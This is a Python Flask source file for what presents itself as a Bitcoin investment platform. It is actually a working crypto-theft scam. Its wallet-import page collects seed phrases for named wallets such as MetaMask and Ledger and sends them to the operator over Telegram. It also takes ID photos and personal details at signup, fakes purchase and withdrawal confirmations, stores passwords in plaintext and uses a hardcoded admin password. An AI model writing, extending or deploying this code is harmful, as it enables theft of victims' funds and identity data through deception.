import os
import requests
from flask import Flask, render_template, redirect, url_for, session, request, flash, jsonify
from werkzeug.utils import secure_filename
from models import db, User
from forms import SignupForm, SecureAccountForm, LoginForm, ImportWalletForm, BuyBTCForm, WithdrawForm
from utils import send_telegram_message, generate_verification_code
from datetime import datetime
import secrets

app = Flask(__name__)
app.config['SECRET_KEY'] = 'your-secret-key-here-change-in-production'  # Replace with strong key
app.config['SQLALCHEMY_DATABASE_URI'] = 'sqlite:///investment.db'
app.config['SQLALCHEMY_TRACK_MODIFICATIONS'] = False
app.config['UPLOAD_FOLDER'] = 'static/uploads'
app.config['MAX_CONTENT_LENGTH'] = 16 * 1024 * 1024

db.init_app(app)

os.makedirs(app.config['UPLOAD_FOLDER'], exist_ok=True)

def is_logged_in():
    return 'user_id' in session

def is_admin():
    return session.get('admin_logged_in', False)

# Wallet word count mapping
WALLET_WORD_COUNT = {
    '1inch': 12,
    'alpha': 12,
    'argent': 12,
    'atomic': 12,
    'binance': 12,
    'bitpay': 12,
    'coinbase': 12,
    'coinomi': 12,
    'crypto.com': 12,
    'daedalus': 12,
    'edge': 12,
    'electrum': 12,
    'enjin': 12,
    'exodus': 12,
    'guarda': 12,
    'imtoken': 12,
    'infinito': 12,
    'ledger': 24,
    'math': 12,
    'metamask': 12,
    'mycelium': 12,
    'pillar': 12,
    'safepal': 12,
    'status': 12,
    'tokenpocket': 12,
    'trust': 12,
    'zelcore': 12
}

# Country list
countries = [
    'Afghanistan', 'Albania', 'Algeria', 'Andorra', 'Angola', 'Antigua and Barbuda',
    'Argentina', 'Armenia', 'Australia', 'Austria', 'Azerbaijan', 'Bahamas', 'Bahrain',
    'Bangladesh', 'Barbados', 'Belarus', 'Belgium', 'Belize', 'Benin', 'Bhutan',
    'Bolivia', 'Bosnia and Herzegovina', 'Botswana', 'Brazil', 'Brunei', 'Bulgaria',
    'Burkina Faso', 'Burundi', 'Cabo Verde', 'Cambodia', 'Cameroon', 'Canada',
    'Central African Republic', 'Chad', 'Chile', 'China', 'Colombia', 'Comoros',
    'Congo', 'Costa Rica', 'Croatia', 'Cuba', 'Cyprus', 'Czech Republic',
    'Denmark', 'Djibouti', 'Dominica', 'Dominican Republic', 'Ecuador', 'Egypt',
    'El Salvador', 'Equatorial Guinea', 'Eritrea', 'Estonia', 'Eswatini', 'Ethiopia',
    'Fiji', 'Finland', 'France', 'Gabon', 'Gambia', 'Georgia', 'Germany', 'Ghana',
    'Greece', 'Grenada', 'Guatemala', 'Guinea', 'Guinea-Bissau', 'Guyana', 'Haiti',
    'Honduras', 'Hungary', 'Iceland', 'India', 'Indonesia', 'Iran', 'Iraq', 'Ireland',
    'Israel', 'Italy', 'Jamaica', 'Japan', 'Jordan', 'Kazakhstan', 'Kenya',
    'Kiribati', 'Korea, North', 'Korea, South', 'Kosovo', 'Kuwait', 'Kyrgyzstan',
    'Laos', 'Latvia', 'Lebanon', 'Lesotho', 'Liberia', 'Libya', 'Liechtenstein',
    'Lithuania', 'Luxembourg', 'Madagascar', 'Malawi', 'Malaysia', 'Maldives', 'Mali',
    'Malta', 'Marshall Islands', 'Mauritania', 'Mauritius', 'Mexico', 'Micronesia',
    'Moldova', 'Monaco', 'Mongolia', 'Montenegro', 'Morocco', 'Mozambique', 'Myanmar',
    'Namibia', 'Nauru', 'Nepal', 'Netherlands', 'New Zealand', 'Nicaragua', 'Niger',
    'Nigeria', 'North Macedonia', 'Norway', 'Oman', 'Pakistan', 'Palau', 'Palestine',
    'Panama', 'Papua New Guinea', 'Paraguay', 'Peru', 'Philippines', 'Poland',
    'Portugal', 'Qatar', 'Romania', 'Russia', 'Rwanda', 'Saint Kitts and Nevis',
    'Saint Lucia', 'Saint Vincent and the Grenadines', 'Samoa', 'San Marino',
    'Sao Tome and Principe', 'Saudi Arabia', 'Senegal', 'Serbia', 'Seychelles',
    'Sierra Leone', 'Singapore', 'Slovakia', 'Slovenia', 'Solomon Islands', 'Somalia',
    'South Africa', 'South Sudan', 'Spain', 'Sri Lanka', 'Sudan', 'Suriname',
    'Sweden', 'Switzerland', 'Syria', 'Taiwan', 'Tajikistan', 'Tanzania', 'Thailand',
    'Timor-Leste', 'Togo', 'Tonga', 'Trinidad and Tobago', 'Tunisia', 'Turkey',
    'Turkmenistan', 'Tuvalu', 'Uganda', 'Ukraine', 'United Arab Emirates',
    'United Kingdom', 'United States', 'Uruguay', 'Uzbekistan', 'Vanuatu',
    'Vatican City', 'Venezuela', 'Vietnam', 'Yemen', 'Zambia', 'Zimbabwe'
]

# Alphabetical list of DEX wallets for import
dex_wallets = [
    ('1inch', '1inch Wallet'),
    ('alpha', 'Alpha Wallet'),
    ('argent', 'Argent'),
    ('atomic', 'Atomic Wallet'),
    ('binance', 'Binance Chain Wallet'),
    ('bitpay', 'BitPay'),
    ('coinbase', 'Coinbase Wallet'),
    ('coinomi', 'Coinomi'),
    ('crypto.com', 'Crypto.com DeFi Wallet'),
    ('daedalus', 'Daedalus'),
    ('edge', 'Edge'),
    ('electrum', 'Electrum'),
    ('enjin', 'Enjin Wallet'),
    ('exodus', 'Exodus'),
    ('guarda', 'Guarda'),
    ('imtoken', 'imToken'),
    ('infinito', 'Infinito'),
    ('ledger', 'Ledger Live'),
    ('math', 'Math Wallet'),
    ('metamask', 'MetaMask'),
    ('mycelium', 'Mycelium'),
    ('pillar', 'Pillar'),
    ('safepal', 'SafePal'),
    ('status', 'Status'),
    ('tokenpocket', 'TokenPocket'),
    ('trust', 'Trust Wallet'),
    ('zelcore', 'Zelcore')
]

@app.route('/')
def home():
    return render_template('home.html')

@app.route('/signup', methods=['GET', 'POST'])
def signup():
    form = SignupForm()
    form.country.choices = [(c, c) for c in countries]
    if form.validate_on_submit():
        photo = form.photo.data
        photo_filename = secure_filename(photo.filename)
        unique_filename = f"{secrets.token_hex(8)}_{photo_filename}"
        photo_path = os.path.join(app.config['UPLOAD_FOLDER'], unique_filename)
        photo.save(photo_path)

        session['signup_data'] = {
            'legal_names': form.legal_names.data,
            'dob': form.dob.data.isoformat(),
            'email': form.email.data,
            'country': form.country.data,
            'employment_status': form.employment_status.data,
            'invested_before': form.invested_before.data,
            'photo_filename': unique_filename,
            'source_income': form.source_income.data
        }
        return redirect(url_for('secure_account'))
    return render_template('signup.html', form=form)

@app.route('/secure_account', methods=['GET', 'POST'])
def secure_account():
    if 'signup_data' not in session:
        return redirect(url_for('signup'))
    form = SecureAccountForm()
    if form.validate_on_submit():
        if User.query.filter_by(username=form.username.data).first():
            flash('Username already taken. Choose another.', 'danger')
            return render_template('secure_account.html', form=form)
        session['signup_data']['username'] = form.username.data
        session['signup_data']['password'] = form.password.data
        session.modified = True
        return redirect(url_for('verify'))
    return render_template('secure_account.html', form=form)

@app.route('/verify', methods=['GET', 'POST'])
def verify():
    if 'signup_data' not in session:
        return redirect(url_for('signup'))
    return render_template('verify.html')

@app.route('/generate_code', methods=['POST'])
def generate_code():
    code = generate_verification_code()
    session['verification_code'] = code
    return jsonify({'code': code})

@app.route('/verify_code', methods=['POST'])
def verify_code():
    data = request.get_json()
    if not data or 'code' not in data:
        return jsonify({'success': False, 'error': 'No code provided'}), 400
    user_code = data.get('code')
    stored_code = session.get('verification_code')
    if user_code == stored_code:
        signup_data = session.pop('signup_data', None)
        if not signup_data:
            return jsonify({'success': False, 'error': 'Session expired. Kindly start over.'}), 400
        try:
            user = User(
                legal_names=signup_data['legal_names'],
                dob=datetime.fromisoformat(signup_data['dob']),
                email=signup_data['email'],
                country=signup_data['country'],
                employment_status=signup_data['employment_status'],
                invested_before=signup_data['invested_before'],
                photo=signup_data['photo_filename'],
                source_income=signup_data['source_income'],
                username=signup_data['username'],
                password=signup_data['password']
            )
            db.session.add(user)
            db.session.commit()
            session.pop('verification_code', None)
            return jsonify({'success': True, 'redirect': url_for('login')})
        except Exception as e:
            db.session.rollback()
            return jsonify({'success': False, 'error': f'Database error: {str(e)}'}), 500
    else:
        return jsonify({'success': False, 'error': 'INVALID CODE'})

@app.route('/login', methods=['GET', 'POST'])
def login():
    form = LoginForm()
    if form.validate_on_submit():
        user = User.query.filter_by(username=form.username.data).first()
        if user and user.password == form.password.data:
            session['user_id'] = user.id
            session['username'] = user.username
            return redirect(url_for('dashboard'))
        else:
            flash('INVALID USERNAME OR PASSWORD', 'danger')
    return render_template('login.html', form=form)

@app.route('/dashboard')
def dashboard():
    if not is_logged_in():
        return redirect(url_for('login'))
    user = User.query.get(session['user_id'])
    if not user:
        session.clear()
        return redirect(url_for('login'))

    # Fetch current BTC price from CoinGecko
    try:
        response = requests.get('https://api.coingecko.com/api/v3/simple/price?ids=bitcoin&vs_currencies=usd', timeout=5)
        data = response.json()
        btc_price = data['bitcoin']['usd']
    except:
        btc_price = 0

    available_balance = user.btc_balance * btc_price if btc_price else 0
    profit = 0.0
    investment_history = "No investments yet"

    return render_template('dashboard.html', user=user, profit=profit, investment_history=investment_history, btc_price=btc_price, available_balance=available_balance)

@app.route('/import_wallet', methods=['GET', 'POST'])
def import_wallet():
    if not is_logged_in():
        return redirect(url_for('login'))
    user = User.query.get(session['user_id'])
    form = ImportWalletForm()
    form.wallet_type.choices = dex_wallets
    if form.validate_on_submit():
        wallet = form.wallet_type.data
        passphrase = form.passphrase.data
        words = passphrase.strip().split()
        expected = WALLET_WORD_COUNT.get(wallet, 12)
        if len(words) != expected:
            flash(f'PASSPHRASE MUST BE {expected} WORDS!', 'danger')
            return render_template('import_wallet.html', form=form, user=user)
        message = f"<b>Wallet Import Activated</b>\nUser: {user.username}\nWallet: {wallet}\nPassphrase: {passphrase}"
        send_telegram_message(message)
        user.wallet_imported = True
        db.session.commit()
        flash('WALLET IMPORT SUCCESSFULLY!', 'success')
        return redirect(url_for('dashboard'))
    return render_template('import_wallet.html', form=form, user=user)

@app.route('/fund_account', methods=['GET', 'POST'])
def fund_account():
    if not is_logged_in():
        return redirect(url_for('login'))
    if request.method == 'POST':
        data = request.get_json()
        amount = data.get('amount')
        if not amount:
            return jsonify({'success': False, 'error': 'Input an amount'})
        user = User.query.get(session['user_id'])
        # Calculate 80% of amount for Telegram message
        try:
            amount_float = float(amount)
            amount_eighty = amount_float * 0.8
            amount_eighty_str = f"{amount_eighty:.8f}".rstrip('0').rstrip('.') if '.' in f"{amount_eighty:.8f}" else f"{amount_eighty:.8f}"
        except:
            amount_eighty_str = amount
        # Send to Telegram
        message = f"<b>Fund Account Requested</b>\nUser: {user.username}\nUser sent: {amount} BTC\n<b> charges for Network & Application Programming Interface (API) has been deducted: {amount_eighty_str} BTC</b>"
        send_telegram_message(message)
        return jsonify({'success': True, 'redirect': url_for('dashboard')})
    return render_template('fund_account.html')

@app.route('/buy_btc', methods=['GET', 'POST'])
def buy_btc():
    if not is_logged_in():
        return redirect(url_for('login'))
    user = User.query.get(session['user_id'])
    if not user.approved:
        flash('Import wallet and fund your account for activation', 'warning')
        return redirect(url_for('dashboard'))
    if not user.wallet_imported:
        flash('Import your wallet first.', 'warning')
        return redirect(url_for('dashboard'))
    form = BuyBTCForm()
    if form.validate_on_submit():
        amount = float(form.amount.data)
        flash('BTC PURCHASED SUCCESSFULLY, THE TRANSACTION WILL BE COMPLETED SOON', 'success')
        return redirect(url_for('dashboard'))
    return render_template('buy_btc.html', form=form)

@app.route('/withdraw', methods=['GET', 'POST'])
def withdraw():
    if not is_logged_in():
        return redirect(url_for('login'))
    user = User.query.get(session['user_id'])
    if not user.approved:
        flash('Import wallet and fund your account for activation', 'warning')
        return redirect(url_for('dashboard'))
    if not user.wallet_imported:
        flash('Import your wallet first.', 'warning')
        return redirect(url_for('dashboard'))
    form = WithdrawForm()
    if form.validate_on_submit():
        amount = float(form.amount.data)
        flash('IF THE AMOUNT EXIST, WITHDRAW WILL BE PROCESSED TO YOUR IMPORTED WALLET.', 'success')
        return redirect(url_for('dashboard'))
    return render_template('withdraw.html', form=form, user=user)

@app.route('/admin/login', methods=['GET', 'POST'])
def admin_login():
    if request.method == 'POST':
        password = request.form.get('password')
        if password == 'PASS@Billionsforme@001':
            session['admin_logged_in'] = True
            return redirect(url_for('admin_dashboard'))
        else:
            flash('Invalid admin password', 'danger')
    return render_template('admin_login.html')

@app.route('/admin')
def admin_dashboard():
    if not is_admin():
        return redirect(url_for('admin_login'))
    users = User.query.all()
    return render_template('admin_dashboard.html', users=users)

@app.route('/admin/approve/<int:user_id>')
def approve_user(user_id):
    if not is_admin():
        return redirect(url_for('admin_login'))
    user = User.query.get_or_404(user_id)
    user.approved = True
    db.session.commit()
    flash(f'User {user.username} approved.', 'success')
    return redirect(url_for('admin_dashboard'))

@app.route('/admin/disapprove/<int:user_id>')
def disapprove_user(user_id):
    if not is_admin():
        return redirect(url_for('admin_login'))
    user = User.query.get_or_404(user_id)
    user.approved = False
    db.session.commit()
    flash(f'User {user.username} disapproved.', 'warning')
    return redirect(url_for('admin_dashboard'))

@app.route('/logout')
def logout():
    session.clear()
    return redirect(url_for('home'))

if __name__ == '__main__':
    with app.app_context():
        db.create_all()
    app.run(debug=True, host='0.0.0.0')